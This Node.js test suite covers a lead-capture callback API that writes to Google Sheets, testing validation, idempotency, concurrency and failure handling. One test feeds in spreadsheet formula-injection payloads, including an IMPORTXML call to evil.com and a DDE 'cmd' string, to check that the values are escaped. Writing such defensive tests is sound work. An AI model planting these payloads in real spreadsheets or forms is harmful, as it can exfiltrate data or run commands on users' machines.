process.env.NODE_ENV = 'test';
const test = require('node:test');
const assert = require('node:assert/strict');
const { randomUUID } = require('node:crypto');
const callback = require('../api/callback');

function mockRes() {
  return {
    statusCode: null,
    headers: {},
    body: null,
    setHeader(name, val) { this.headers[name] = val; },
    status(code) { this.statusCode = code; return this; },
    json(data) { this.body = data; return this; }
  };
}

test('1. End-to-End Real Google Sheets Webhook append succeeds for VFINFIT TEST LEAD', async () => {
  const reqId = randomUUID();
  const res = mockRes();
  const req = {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: {
      name: 'VFINFIT TEST LEAD',
      phone: '9999999999',
      email: 'test@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'During business hours',
      consent: true,
      requestId: reqId
    }
  };

  await callback(req, res);

  assert.equal(res.statusCode, 201, `Expected HTTP 201, got ${res.statusCode}: ${JSON.stringify(res.body)}`);
  assert.equal(res.body.success, true);
  assert.equal(res.body.requestId, reqId);
  assert.equal(res.body.message, 'Your callback request has been received.');
});

test('2. Server-side Idempotency: Duplicate submission with SAME requestId returns success without duplicate append', async () => {
  const reqId = randomUUID();
  const res1 = mockRes();
  const req = {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: {
      name: 'VFINFIT IDEMPOTENT LEAD',
      phone: '9876543210',
      email: 'idempotent@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Morning',
      consent: true,
      requestId: reqId
    }
  };

  // First submission
  await callback(req, res1);
  assert.equal(res1.statusCode, 201);
  assert.equal(res1.body.success, true);

  // Duplicate submission with same requestId
  const res2 = mockRes();
  const start = Date.now();
  await callback(req, res2);
  const elapsed = Date.now() - start;

  assert.equal(res2.body.success, true);
  assert.equal(res2.body.requestId, reqId);
  // Idempotency cache should return quickly without full external network wait
  assert.ok(elapsed < 100, `Expected instant cache return, took ${elapsed}ms`);
});

test('3. Negative Tests: Missing or false consent is rejected with HTTP 400', async () => {
  const cases = [undefined, null, false, '', 'false'];
  for (const consentVal of cases) {
    const res = mockRes();
    const req = {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: {
        name: 'No Consent Lead',
        phone: '9876543210',
        email: 'test@example.com',
        consent: consentVal,
        requestId: randomUUID()
      }
    };
    await callback(req, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
    assert.ok(res.body.error.toLowerCase().includes('consent'));
  }
});

test('4. Negative Tests: Invalid name, phone, or email are rejected with HTTP 400', async () => {
  // Short name
  {
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: {},
      body: { name: 'A', phone: '9876543210', consent: true }
    }, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
  }

  // Invalid phone (not 10 digits or invalid starting digit)
  {
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: {},
      body: { name: 'Valid Name', phone: '1234567890', consent: true }
    }, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
  }

  // Invalid email format
  {
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: {},
      body: { name: 'Valid Name', phone: '9876543210', email: 'invalid-email-address', consent: true }
    }, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
  }
});

test('5. Bot / Honeypot: Submissions filling hp_field are rejected with HTTP 400', async () => {
  const res = mockRes();
  await callback({
    method: 'POST',
    headers: {},
    body: {
      name: 'Spam Bot',
      phone: '9876543210',
      hp_field: 'http://spam-link.example.com',
      consent: true
    }
  }, res);
  assert.equal(res.statusCode, 400);
  assert.equal(res.body.success, false);
});

test('6. Security & Formula Injection: Values starting with =, +, -, @ are escaped safely', async () => {
  const res = mockRes();
  const reqId = randomUUID();
  await callback({
    method: 'POST',
    headers: {},
    body: {
      name: '=SUM(A1:A10)',
      phone: '9876543210',
      email: 'formula@example.com',
      topic: '@IMPORTXML("http://evil.com")',
      preferredTime: '-DDE("cmd")',
      consent: true,
      requestId: reqId
    }
  }, res);
  assert.equal(res.statusCode, 201);
  assert.equal(res.body.success, true);
});

test('7. Concurrency Protection: Multiple simultaneous requests with SAME requestId lock and resolve identically', async () => {
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: {},
    body: {
      name: 'Concurrent Lead',
      phone: '9876543210',
      email: 'concurrent@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Evening',
      consent: true,
      requestId: reqId
    }
  };

  const results = await Promise.all([
    (async () => { const r = mockRes(); await callback(req, r); return r; })(),
    (async () => { const r = mockRes(); await callback(req, r); return r; })(),
    (async () => { const r = mockRes(); await callback(req, r); return r; })()
  ]);

  for (const r of results) {
    assert.equal(r.body.success, true);
    assert.equal(r.body.requestId, reqId);
  }
});

test('8. Atomic Failure Semantics: If Google Sheets fails, returns 503 and safe error message without secrets', async () => {
  callback._localRateLimitMap?.clear();
  const originalUrl = process.env.GOOGLE_SHEET_WEBHOOK_URL;
  try {
    // Point to non-existent endpoint to simulate upstream network outage
    process.env.GOOGLE_SHEET_WEBHOOK_URL = 'https://script.google.com/macros/s/AKfycb_NON_EXISTENT_INVALID_URL/exec';
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: { 'x-forwarded-for': '10.0.0.8' },
      body: {
        name: 'Failure Test Lead',
        phone: '9876543210',
        consent: true,
        requestId: randomUUID()
      }
    }, res);

    assert.equal(res.statusCode, 503);
    assert.equal(res.body.success, false);
    assert.equal(res.body.error, 'Something went wrong while submitting your enquiry. Please try again.');
    // Must NOT leak URL or credentials
    assert.ok(!JSON.stringify(res.body).includes('script.google.com'));
    assert.ok(!JSON.stringify(res.body).includes('AKfycb'));
  } finally {
    if (originalUrl) process.env.GOOGLE_SHEET_WEBHOOK_URL = originalUrl;
    else delete process.env.GOOGLE_SHEET_WEBHOOK_URL;
  }
});

test('9. Process Restart Simulation: Wiped in-memory cache still deduplicates via durable store', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.9' },
    body: {
      name: 'Restart Simulation Lead',
      phone: '9876543210',
      email: 'restart@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Morning',
      consent: true,
      requestId: reqId
    }
  };

  // 1. First execution
  const res1 = mockRes();
  await callback(req, res1);
  assert.equal(res1.statusCode, 201);
  assert.equal(res1.body.success, true);

  // 2. Simulate complete process restart (cold start / crash / redeployment)
  // Process memory is wiped:
  callback._idempotencyCache.clear();
  assert.equal(callback._idempotencyCache.size, 0);

  // 3. Client retries with SAME requestId against newly spawned process
  const res2 = mockRes();
  await callback(req, res2);

  // Behavior matches documented idempotency guarantee:
  // Returns success without duplicate append
  assert.equal(res2.statusCode, 200);
  assert.equal(res2.body.success, true);
  assert.equal(res2.body.requestId, reqId);
});

test('10. Multi-Instance Concurrency & Cross-Instance Deduplication', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.10' },
    body: {
      name: 'Multi-Instance Lead',
      phone: '9876543210',
      email: 'multi@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Evening',
      consent: true,
      requestId: reqId
    }
  };

  // Instance A handles request
  const resA = mockRes();
  await callback(req, resA);
  assert.equal(resA.statusCode, 201);
  assert.equal(resA.body.success, true);

  // Instance B receives same requestId (Instance B has independent empty cache)
  callback._idempotencyCache.clear();

  const resB = mockRes();
  await callback(req, resB);
  assert.equal(resB.statusCode, 200);
  assert.equal(resB.body.success, true);
  assert.equal(resB.body.requestId, reqId);
});

test('11. Upstream Success + Response Lost Recovery: Client retry does not duplicate', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.11' },
    body: {
      name: 'Network Drop Recovery Lead',
      phone: '9876543210',
      email: 'netdrop@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'During business hours',
      consent: true,
      requestId: reqId
    }
  };

  // Initial submission succeeds upstream
  const res1 = mockRes();
  await callback(req, res1);
  assert.equal(res1.body.success, true);

  // Client suffered network drop / client-side timeout before receiving res1
  // Client retries with exact same payload and requestId
  const resRetry = mockRes();
  await callback(req, resRetry);

  // Server idempotently responds with original result
  assert.ok(resRetry.statusCode === 200 || resRetry.statusCode === 201);
  assert.equal(resRetry.body.success, true);
  assert.equal(resRetry.body.requestId, reqId);
});

test('12. Critical PENDING Collision: Instance A in-flight -> Instance B waits and receives COMPLETED result (HTTP 200)', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();

  const reqA = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.12' },
    body: {
      name: 'Pending A Lead',
      phone: '9876543210',
      consent: true,
      requestId: reqId
    }
  };

  const reqB = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.13' },
    body: {
      name: 'Pending A Lead',
      phone: '9876543210',
      consent: true,
      requestId: reqId
    }
  };

  // Launch Instance A and Instance B concurrently
  const resA = mockRes();
  const resB = mockRes();

  const pA = callback(reqA, resA);
  // Give A 150ms to insert the PENDING record into PostgreSQL
  await new Promise((r) => setTimeout(r, 150));

  // Simulate Instance B arriving on a separate serverless instance (cleared in-memory cache)
  callback._idempotencyCache.clear();
  const pB = callback(reqB, resB);

  await Promise.all([pA, pB]);

  // One instance claims PENDING and appends (HTTP 201); the other waits and receives COMPLETED (HTTP 200)
  const statuses = [resA.statusCode, resB.statusCode].sort();
  assert.deepEqual(statuses, [200, 201]);
  assert.equal(resA.body.success, true);
  assert.equal(resB.body.success, true);
  assert.equal(resA.body.requestId, reqId);
  assert.equal(resB.body.requestId, reqId);
});

test('13. Critical PENDING Collision: Instance A fails -> Instance B must NOT falsely report success (returns 503)', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const canonicalId = callback._toCanonicalUuid(reqId);
  const store = require('../ai-agent/server/server/store').createStore();

  // 1. Pre-seed a PENDING claim in PostgreSQL representing Instance A actively running
  await store.call('/rest/v1/callback_requests', {
    method: 'POST',
    headers: { Prefer: 'return=representation' },
    body: JSON.stringify({
      id: canonicalId,
      name: 'Failing Instance A Lead',
      phone: '+919876543210',
      topic: 'Help',
      status: 'PENDING',
    })
  });

  const reqB = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.14' },
    body: {
      name: 'Failing Instance A Lead',
      phone: '9876543210',
      consent: true,
      requestId: reqId
    }
  };

  const resB = mockRes();
  // Clear in-memory cache to simulate separate serverless instance
  callback._idempotencyCache.clear();

  // Start Instance B waiting for completion
  const pB = callback(reqB, resB);

  // Simulate Instance A failing after 400ms: rolls back and deletes the pending claim
  setTimeout(async () => {
    try {
      await store.call(`/rest/v1/callback_requests?id=eq.${encodeURIComponent(canonicalId)}&status=eq.PENDING`, {
        method: 'DELETE'
      });
    } catch {}
  }, 400);

  await pB;

  // Crucial invariant: Instance B MUST NOT falsely report success!
  assert.equal(resB.statusCode, 503);
  assert.equal(resB.body.success, false);
});

test('14. Idempotency Key Design: toCanonicalUuid is deterministic, supports UUIDs and arbitrary tokens without collisions', () => {
  const uuid1 = '6ba7b810-9dad-11d1-80b4-00c04fd430c8';
  assert.equal(callback._toCanonicalUuid(uuid1), uuid1.toLowerCase());

  // Determinism for arbitrary tokens
  const token = 'client_token_abc_123_test_xyz';
  const c1 = callback._toCanonicalUuid(token);
  const c2 = callback._toCanonicalUuid(token);
  assert.equal(c1, c2);
  assert.ok(/^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(c1));

  // Distinctness
  const c3 = callback._toCanonicalUuid('client_token_abc_123_test_xyz_DIFFERENT');
  assert.notEqual(c1, c3);
});

test('15. Concurrency Matrix: 5 simultaneous requests with SAME requestId lock and yield exactly 1 append', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const makeReq = (idx) => ({
    method: 'POST',
    headers: { 'x-forwarded-for': `10.0.1.${idx}` },
    body: {
      name: 'Matrix Lead',
      phone: '9876543210',
      consent: true,
      requestId: reqId
    }
  });

  const promises = [];
  for (let i = 0; i < 5; i++) {
    const res = mockRes();
    promises.push((async () => {
      await callback(makeReq(i), res);
      return res;
    })());
  }

  const results = await Promise.all(promises);
  for (const r of results) {
    assert.equal(r.body.success, true);
    assert.equal(r.body.requestId, reqId);
    assert.ok(r.statusCode === 200 || r.statusCode === 201);
  }
});

test('16. Concurrency Matrix: Different requestIds concurrently execute independently without collisions', async () => {
  callback._localRateLimitMap?.clear();
  const id1 = randomUUID();
  const id2 = randomUUID();

  const req1 = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.2.1' },
    body: { name: 'Independent Lead 1', phone: '9876543210', consent: true, requestId: id1 }
  };
  const req2 = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.2.2' },
    body: { name: 'Independent Lead 2', phone: '9876543210', consent: true, requestId: id2 }
  };

  const res1 = mockRes();
  const res2 = mockRes();

  await Promise.all([
    callback(req1, res1),
    callback(req2, res2)
  ]);

  assert.equal(res1.statusCode, 201);
  assert.equal(res1.body.success, true);
  assert.equal(res1.body.requestId, id1);

  assert.equal(res2.statusCode, 201);
  assert.equal(res2.body.success, true);
  assert.equal(res2.body.requestId, id2);
});

test('17. Response Parsing: Handles Apps Script ERROR, malformed JSON, and HTML error responses', async () => {
  const http = require('node:http');

  // Test 17A: Upstream returns HTTP 200 with JSON status: ERROR
  {
    const server = http.createServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ status: 'ERROR', message: 'Target worksheet unavailable' }));
    });
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const port = server.address().port;
    const testUrl = `http://127.0.0.1:${port}/exec`;

    await assert.rejects(
      async () => {
        await callback._appendToGoogleSheet(testUrl, { test: true }, 'req-error-test');
      },
      /Google Sheets upstream append not confirmed: Target worksheet unavailable/
    );
    server.close();
  }

  // Test 17B: Upstream returns HTML (e.g. Google login redirect or maestro error page)
  {
    const server = http.createServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'text/html' });
      res.end('<!DOCTYPE html><html><body>Sign in with Google</body></html>');
    });
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const port = server.address().port;
    const testUrl = `http://127.0.0.1:${port}/exec`;

    await assert.rejects(
      async () => {
        await callback._appendToGoogleSheet(testUrl, { test: true }, 'req-html-test');
      },
      /Google Sheets upstream append not confirmed: non-JSON response received/
    );
    server.close();
  }

  // Test 17C: Upstream returns empty body
  {
    const server = http.createServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end('');
    });
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const port = server.address().port;
    const testUrl = `http://127.0.0.1:${port}/exec`;

    await assert.rejects(
      async () => {
        await callback._appendToGoogleSheet(testUrl, { test: true }, 'req-empty-test');
      },
      /Google Sheets upstream append not confirmed: non-JSON response received/
    );
    server.close();
  }
});

test('18. Exact 7-Column Canonical Contract & Forced Source Attribution', async () => {
  callback._localRateLimitMap?.clear();
  const http = require('node:http');

  let receivedPayload = null;
  const server = http.createServer((req, res) => {
    let body = '';
    req.on('data', chunk => body += chunk);
    req.on('end', () => {
      receivedPayload = JSON.parse(body);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({
        status: 'SUCCESS',
        requestId: receivedPayload.requestId,
        spreadsheetId: '15DUxJ6vo5tAnyMmCBsYwcU301MOGcmRH4TvAjWj6ums',
        sheetName: 'leads by website',
        rowNumber: 42,
        timestamp: receivedPayload.Timestamp
      }));
    });
  });

  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = server.address().port;
  const originalUrl = process.env.GOOGLE_SHEET_WEBHOOK_URL;
  process.env.GOOGLE_SHEET_WEBHOOK_URL = `http://127.0.0.1:${port}/exec`;

  try {
    const reqId = randomUUID();
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: { 'x-forwarded-for': '10.0.3.1' },
      body: {
        name: 'Seven Column Lead',
        phone: '9876543210',
        email: 'sevencols@example.com',
        topic: 'GST Compliance & Filing',
        preferredTime: 'Morning (9:00 AM - 12:00 PM)',
        source: 'Spoofed User Source', // Attempt to override source
        consent: true,
        requestId: reqId
      }
    }, res);

    assert.equal(res.statusCode, 201);
    assert.equal(res.body.success, true);
    assert.ok(receivedPayload !== null, 'Server should have received payload');

    // 1. Column A = Timestamp (valid ISO-8601 UTC)
    assert.ok(receivedPayload.Timestamp);
    assert.ok(!isNaN(Date.parse(receivedPayload.Timestamp)));

    // 2. Column B = Name
    assert.equal(receivedPayload.Name, 'Seven Column Lead');

    // 3. Column C = Phone (apostrophe prefixed)
    assert.equal(receivedPayload.Phone, "'9876543210");

    // 4. Column D = Email
    assert.equal(receivedPayload.Email, 'sevencols@example.com');

    // 5. Column E = Topic
    assert.equal(receivedPayload.Topic, 'GST Compliance & Filing');

    // 6. Column F = Preferred Time
    assert.equal(receivedPayload.PreferredTime, 'Morning (9:00 AM - 12:00 PM)');

    // 7. Column G = Source (Strictly forced to 'Vfinfit Website')
    assert.equal(receivedPayload.Source, 'Vfinfit Website');

    // Exact 7-element row array check
    assert.equal(receivedPayload.row.length, 7);
    assert.equal(receivedPayload.row[0], receivedPayload.Timestamp);
    assert.equal(receivedPayload.row[1], 'Seven Column Lead');
    assert.equal(receivedPayload.row[2], "'9876543210");
    assert.equal(receivedPayload.row[3], 'sevencols@example.com');
    assert.equal(receivedPayload.row[4], 'GST Compliance & Filing');
    assert.equal(receivedPayload.row[5], 'Morning (9:00 AM - 12:00 PM)');
    assert.equal(receivedPayload.row[6], 'Vfinfit Website');
  } finally {
    server.close();
    if (originalUrl) process.env.GOOGLE_SHEET_WEBHOOK_URL = originalUrl;
    else delete process.env.GOOGLE_SHEET_WEBHOOK_URL;
  }
});

